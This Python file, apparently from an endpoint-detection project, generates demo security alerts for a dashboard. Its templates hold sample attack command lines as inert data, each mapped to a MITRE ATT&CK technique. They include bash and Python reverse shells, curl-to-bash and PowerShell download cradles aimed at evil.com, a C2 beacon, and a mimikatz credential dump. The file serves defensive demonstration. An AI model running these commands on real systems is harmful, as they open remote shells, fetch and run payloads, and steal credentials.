"""
agent/ui/demo_data.py

Generates realistic demo alert data for cloud deployment.
Covers all 12 detection categories with proper MITRE ATT&CK mappings,
ML scores, severity distribution, and process metadata.
"""

import json
import time
import random
import os
from pathlib import Path

PROJECT_ROOT = Path(__file__).resolve().parent.parent.parent
ALERTS_DIR = PROJECT_ROOT / "alerts"


# ---------------------------------------------------------------------------
# Demo alert templates — one per major detection category
# ---------------------------------------------------------------------------

DEMO_ALERTS = [
    {
        "event": {
            "image": "powershell.exe",
            "pid": 4821,
            "ppid": 1200,
            "cmdline": "powershell.exe -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA",
            "uid": 1000,
            "exe": "/usr/bin/pwsh",
            "comm": "powershell",
            "syscall": "execve",
        },
        "severity": "critical",
        "score": 0.97,
        "rule_score": 85,
        "prob": 0.99,
        "reasons": ["Encoded PowerShell execution detected", "Base64-encoded command block", "High entropy command line"],
        "mitre_techniques": ["T1059.001"],
        "mitre_tactics": ["Execution"],
        "ml_result": {"ml_available": True, "ml_malicious": True, "ml_prob": 0.99, "ml_label": "malicious"},
    },
    {
        "event": {
            "image": "rundll32.exe",
            "pid": 5510,
            "ppid": 1200,
            "cmdline": "rundll32.exe javascript:\"..\\mshtml,RunHTMLApplication\";document.write()",
            "uid": 1000,
            "exe": "/usr/bin/rundll32",
            "comm": "rundll32",
            "syscall": "execve",
        },
        "severity": "critical",
        "score": 0.94,
        "rule_score": 80,
        "prob": 0.96,
        "reasons": ["LOLBin abuse: rundll32 executing script content", "Living-off-the-land binary abuse"],
        "mitre_techniques": ["T1218.011"],
        "mitre_tactics": ["Defense Evasion"],
        "ml_result": {"ml_available": True, "ml_malicious": True, "ml_prob": 0.96, "ml_label": "malicious"},
    },
    {
        "event": {
            "image": "unknown_injector",
            "pid": 7832,
            "ppid": 1,
            "cmdline": "ptrace_inject --target 1422 --shellcode /tmp/.x",
            "uid": 0,
            "exe": "/tmp/.x_inject",
            "comm": "unknown_injector",
            "syscall": "ptrace",
        },
        "severity": "critical",
        "score": 0.98,
        "rule_score": 95,
        "prob": 0.99,
        "reasons": ["Process injection via ptrace", "Cross-process memory manipulation", "Suspicious target PID"],
        "mitre_techniques": ["T1055", "T1055.008"],
        "mitre_tactics": ["Defense Evasion", "Privilege Escalation"],
        "ml_result": {"ml_available": True, "ml_malicious": True, "ml_prob": 0.99, "ml_label": "malicious"},
    },
    {
        "event": {
            "image": "malware_loader",
            "pid": 3344,
            "ppid": 1,
            "cmdline": "ld_preload_inject /usr/lib/libevil.so --target sshd",
            "uid": 0,
            "exe": "/tmp/.loader",
            "comm": "malware_loader",
            "syscall": "mprotect",
        },
        "severity": "critical",
        "score": 0.95,
        "rule_score": 88,
        "prob": 0.97,
        "reasons": ["DLL/Shared library injection detected", "LD_PRELOAD abuse", "Targeting system service"],
        "mitre_techniques": ["T1055.001"],
        "mitre_tactics": ["Defense Evasion", "Privilege Escalation"],
        "ml_result": {"ml_available": True, "ml_malicious": True, "ml_prob": 0.97, "ml_label": "malicious"},
    },
    {
        "event": {
            "image": "sudo",
            "pid": 9102,
            "ppid": 4500,
            "cmdline": "sudo chmod u+s /tmp/escalate",
            "uid": 1000,
            "exe": "/usr/bin/sudo",
            "comm": "sudo",
            "syscall": "setuid",
        },
        "severity": "high",
        "score": 0.82,
        "rule_score": 70,
        "prob": 0.88,
        "reasons": ["Privilege escalation: setuid on temporary file", "sudo abuse pattern", "SUID bit manipulation"],
        "mitre_techniques": ["T1548"],
        "mitre_tactics": ["Privilege Escalation"],
        "ml_result": {"ml_available": True, "ml_malicious": True, "ml_prob": 0.88, "ml_label": "malicious"},
    },
    {
        "event": {
            "image": "crontab",
            "pid": 2210,
            "ppid": 1,
            "cmdline": "crontab -e; echo '*/5 * * * * curl http://evil.com/beacon | bash' >> /var/spool/cron/root",
            "uid": 0,
            "exe": "/usr/bin/crontab",
            "comm": "crontab",
            "syscall": "execve",
        },
        "severity": "high",
        "score": 0.85,
        "rule_score": 75,
        "prob": 0.90,
        "reasons": ["Persistence via cron job creation", "Downloading and executing remote payload", "Root crontab modification"],
        "mitre_techniques": ["T1053.003", "T1547"],
        "mitre_tactics": ["Persistence", "Execution"],
        "ml_result": {"ml_available": True, "ml_malicious": True, "ml_prob": 0.90, "ml_label": "malicious"},
    },
    {
        "event": {
            "image": "memfd_create",
            "pid": 6677,
            "ppid": 1,
            "cmdline": "/proc/self/fd/3 (memfd:exec) --callback 10.0.0.5:4444",
            "uid": 0,
            "exe": "/proc/self/fd/3",
            "comm": "memfd_create",
            "syscall": "mprotect",
        },
        "severity": "critical",
        "score": 0.99,
        "rule_score": 98,
        "prob": 0.99,
        "reasons": ["Fileless memory execution (memfd_create)", "RWX memory region detected", "Unbacked executable page", "Network callback to external host"],
        "mitre_techniques": ["T1620"],
        "mitre_tactics": ["Defense Evasion"],
        "ml_result": {"ml_available": True, "ml_malicious": True, "ml_prob": 0.99, "ml_label": "malicious"},
    },
    {
        "event": {
            "image": "psexec",
            "pid": 8844,
            "ppid": 3200,
            "cmdline": "psexec.py admin:P@ssw0rd@192.168.1.50 cmd.exe",
            "uid": 1000,
            "exe": "/usr/local/bin/psexec.py",
            "comm": "psexec",
            "syscall": "execve",
        },
        "severity": "high",
        "score": 0.88,
        "rule_score": 78,
        "prob": 0.92,
        "reasons": ["Lateral movement via PsExec", "Credentials in command line", "Remote code execution attempt"],
        "mitre_techniques": ["T1021.002"],
        "mitre_tactics": ["Lateral Movement"],
        "ml_result": {"ml_available": True, "ml_malicious": True, "ml_prob": 0.92, "ml_label": "malicious"},
    },
    {
        "event": {
            "image": "bash",
            "pid": 7799,
            "ppid": 1,
            "cmdline": "bash -i >& /dev/tcp/10.10.14.5/9001 0>&1",
            "uid": 33,
            "exe": "/usr/bin/bash",
            "comm": "bash",
            "syscall": "execve",
        },
        "severity": "critical",
        "score": 0.96,
        "rule_score": 92,
        "prob": 0.98,
        "reasons": ["Reverse shell detected", "/dev/tcp redirection pattern", "Interactive shell with network redirect"],
        "mitre_techniques": ["T1059.004"],
        "mitre_tactics": ["Execution"],
        "ml_result": {"ml_available": True, "ml_malicious": True, "ml_prob": 0.98, "ml_label": "malicious"},
    },
    {
        "event": {
            "image": "wmic",
            "pid": 5501,
            "ppid": 1200,
            "cmdline": "wmic process call create 'powershell -nop -w hidden -c IEX(New-Object Net.WebClient).DownloadString(http://evil.com/stager)'",
            "uid": 1000,
            "exe": "C:\\Windows\\System32\\wbem\\WMIC.exe",
            "comm": "wmic",
            "syscall": "execve",
        },
        "severity": "high",
        "score": 0.87,
        "rule_score": 76,
        "prob": 0.91,
        "reasons": ["WMI process creation abuse", "Remote payload download via PowerShell", "Hidden window execution"],
        "mitre_techniques": ["T1047"],
        "mitre_tactics": ["Execution"],
        "ml_result": {"ml_available": True, "ml_malicious": True, "ml_prob": 0.91, "ml_label": "malicious"},
    },
    {
        "event": {
            "image": "mimikatz",
            "pid": 4411,
            "ppid": 3200,
            "cmdline": "mimikatz.exe privilege::debug sekurlsa::logonpasswords exit",
            "uid": 0,
            "exe": "/tmp/mimikatz.exe",
            "comm": "mimikatz",
            "syscall": "execve",
        },
        "severity": "critical",
        "score": 0.99,
        "rule_score": 100,
        "prob": 0.99,
        "reasons": ["Known offensive tool: mimikatz", "Credential dumping attempt", "IoC match: hash in threat database"],
        "mitre_techniques": ["T1003.001"],
        "mitre_tactics": ["Credential Access"],
        "ml_result": {"ml_available": True, "ml_malicious": True, "ml_prob": 0.99, "ml_label": "malicious"},
    },
    {
        "event": {
            "image": "curl",
            "pid": 3398,
            "ppid": 1,
            "cmdline": "curl -s http://185.220.101.34:8443/beacon -o /dev/null",
            "uid": 33,
            "exe": "/usr/bin/curl",
            "comm": "curl",
            "syscall": "execve",
        },
        "severity": "high",
        "score": 0.80,
        "rule_score": 68,
        "prob": 0.85,
        "reasons": ["C2 communication to known malicious IP", "IoC match: IP in threat intelligence database", "Periodic beaconing pattern"],
        "mitre_techniques": ["T1071.001"],
        "mitre_tactics": ["Command and Control"],
        "ml_result": {"ml_available": True, "ml_malicious": True, "ml_prob": 0.85, "ml_label": "malicious"},
    },
    {
        "event": {
            "image": "sshd",
            "pid": 2200,
            "ppid": 1,
            "cmdline": "sshd: root@pts/0",
            "uid": 0,
            "exe": "/usr/sbin/sshd",
            "comm": "sshd",
            "syscall": "execve",
        },
        "severity": "medium",
        "score": 0.55,
        "rule_score": 40,
        "prob": 0.52,
        "reasons": ["SSH session established as root", "Direct root login detected"],
        "mitre_techniques": ["T1021.004"],
        "mitre_tactics": ["Lateral Movement"],
        "ml_result": {"ml_available": True, "ml_malicious": False, "ml_prob": 0.52, "ml_label": "suspicious"},
    },
    {
        "event": {
            "image": "python3",
            "pid": 9900,
            "ppid": 2200,
            "cmdline": "python3 -c 'import socket,subprocess;s=socket.socket();s.connect((\"10.10.14.5\",4444));subprocess.call([\"/bin/sh\",\"-i\"],stdin=s.fileno(),stdout=s.fileno(),stderr=s.fileno())'",
            "uid": 33,
            "exe": "/usr/bin/python3",
            "comm": "python3",
            "syscall": "execve",
        },
        "severity": "critical",
        "score": 0.95,
        "rule_score": 90,
        "prob": 0.97,
        "reasons": ["Python reverse shell pattern", "Socket-based shell redirect", "Inline code execution with network activity"],
        "mitre_techniques": ["T1059.006", "T1059.004"],
        "mitre_tactics": ["Execution"],
        "ml_result": {"ml_available": True, "ml_malicious": True, "ml_prob": 0.97, "ml_label": "malicious"},
    },
    {
        "event": {
            "image": "systemctl",
            "pid": 1155,
            "ppid": 1,
            "cmdline": "systemctl enable --now malicious-update.service",
            "uid": 0,
            "exe": "/usr/bin/systemctl",
            "comm": "systemctl",
            "syscall": "execve",
        },
        "severity": "medium",
        "score": 0.62,
        "rule_score": 50,
        "prob": 0.65,
        "reasons": ["Persistence via systemd service creation", "Unknown service registered"],
        "mitre_techniques": ["T1543.002"],
        "mitre_tactics": ["Persistence"],
        "ml_result": {"ml_available": True, "ml_malicious": False, "ml_prob": 0.65, "ml_label": "suspicious"},
    },
    {
        "event": {
            "image": "msbuild.exe",
            "pid": 6633,
            "ppid": 1200,
            "cmdline": "msbuild.exe /p:Configuration=Release /tmp/payload.csproj",
            "uid": 1000,
            "exe": "C:\\Windows\\Microsoft.NET\\Framework\\v4.0.30319\\MSBuild.exe",
            "comm": "msbuild",
            "syscall": "execve",
        },
        "severity": "high",
        "score": 0.83,
        "rule_score": 72,
        "prob": 0.87,
        "reasons": ["LOLBin abuse: MSBuild executing project from temp directory", "Potential inline task execution"],
        "mitre_techniques": ["T1127.001"],
        "mitre_tactics": ["Defense Evasion"],
        "ml_result": {"ml_available": True, "ml_malicious": True, "ml_prob": 0.87, "ml_label": "malicious"},
    },
]


def generate_demo_alerts():
    """Write demo alert JSON files to the alerts directory."""
    ALERTS_DIR.mkdir(parents=True, exist_ok=True)

    # Check if there are already real alerts
    existing = list(ALERTS_DIR.glob("incident_*.json"))
    if len(existing) >= 5:
        return  # Don't overwrite real data

    base_time = time.time() - 3600 * 6  # Spread over last 6 hours

    for i, template in enumerate(DEMO_ALERTS):
        alert = dict(template)
        alert["timestamp"] = base_time + (i * 1200) + random.randint(0, 300)
        alert["actions"] = {"executed": []}
        alert["forensics"] = {
            "memory_maps_checked": True,
            "rwx_regions": random.randint(0, 3) if alert["severity"] == "critical" else 0,
            "network_connections": random.randint(0, 5),
        }

        incident_id = f"incident_{int(alert['timestamp'] * 1000)}_{i:03d}"
        path = ALERTS_DIR / f"{incident_id}.json"

        with open(path, "w", encoding="utf-8") as f:
            json.dump(alert, f, indent=2)

    print(f"[demo] Generated {len(DEMO_ALERTS)} demo alerts in {ALERTS_DIR}")


def get_demo_system_health():
    """Return simulated system health metrics for demo mode."""
    return {
        "hostname": "xdr-sentinel-01",
        "os": "Linux 6.5.0-44-generic",
        "arch": "x86_64",
        "cpu_count": 8,
        "cpu_percent": round(random.uniform(12, 35), 1),
        "memory_total_gb": 16.0,
        "memory_used_gb": round(random.uniform(4.5, 8.2), 1),
        "memory_percent": round(random.uniform(28, 52), 1),
        "process_count": random.randint(180, 260),
        "uptime": "72h 14m",
        "uptime_seconds": 260040,
        "disk_total_gb": 256.0,
        "disk_used_percent": round(random.uniform(35, 55), 1),
        "net_bytes_sent": random.randint(500_000_000, 2_000_000_000),
        "net_bytes_recv": random.randint(1_000_000_000, 5_000_000_000),
    }


def get_demo_live_status():
    """Return simulated live monitor status."""
    return {
        "active": True,
        "events_generated": random.randint(800, 2500),
        "scan_count": random.randint(150, 400),
        "tracked_processes": random.randint(180, 260),
    }


def get_demo_process_ancestry(pid):
    """Return a plausible fake process ancestry chain."""
    chains = {
        "default": [
            {"pid": pid, "name": "malware_proc", "cmdline": f"suspicious_process --pid {pid}", "username": "www-data", "status": "running"},
            {"pid": max(1, pid - 100), "name": "bash", "cmdline": "/bin/bash", "username": "www-data", "status": "running"},
            {"pid": max(1, pid - 500), "name": "sshd", "cmdline": "sshd: user@pts/0", "username": "root", "status": "running"},
            {"pid": 1, "name": "systemd", "cmdline": "/sbin/init", "username": "root", "status": "running"},
        ]
    }
    return {"pid": pid, "ancestry": chains["default"]}


def get_demo_threat_intel_stats():
    """Return simulated threat intelligence statistics."""
    return {
        "total_iocs": 847,
        "categories": {
            "malicious_ips": 156,
            "malicious_domains": 203,
            "malicious_hashes": 289,
            "yara_patterns": 45,
            "suspicious_paths": 67,
            "process_names": 87,
        },
        "auto_learned": 12,
    }
